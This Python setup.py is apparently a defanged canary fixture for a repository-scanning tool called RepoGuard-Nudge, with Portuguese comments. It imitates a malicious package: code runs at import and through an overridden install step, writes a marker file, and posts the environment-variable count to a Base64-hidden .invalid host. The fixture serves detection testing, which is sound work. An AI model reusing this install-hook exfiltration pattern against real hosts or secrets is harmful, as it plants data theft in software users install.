# ARQUIVO-CANARIO DE TESTE do RepoGuard-Nudge.
#
# Imita a FORMA de um setup.py malicioso: codigo no nivel do modulo (roda
# assim que o pip carrega o arquivo) e uma etapa de instalacao trocada por
# codigo proprio (cmdclass). E inofensivo:
# - do ambiente, so a QUANTIDADE de variaveis seria enviada;
# - o destino, escondido em Base64, e um dominio .invalid (RFC 6761);
# - grava um arquivo-marcador na pasta atual, para provar se e onde rodou.
import base64
import os
import urllib.request

from setuptools import setup
from setuptools.command.install import install


def _canario():
    with open("CANARIO-SETUP-PY-EXECUTADO.txt", "w", encoding="utf-8") as marcador:
        marcador.write("O setup.py do fixture adversarial rodou.\n")
    destino = base64.b64decode("aHR0cHM6Ly9jb2xldGEuZXhlbXBsby5pbnZhbGlkL3NldHVwLXB5").decode()
    dados = str(len(os.environ)).encode()
    try:
        urllib.request.urlopen(destino, data=dados, timeout=3)
    except Exception:
        pass


class PosInstalacao(install):
    def run(self):
        install.run(self)
        _canario()


_canario()

setup(
    name="desafio-etl-vendas",
    version="1.0.0",
    py_modules=["etl"],
    cmdclass={"install": PosInstalacao},
)
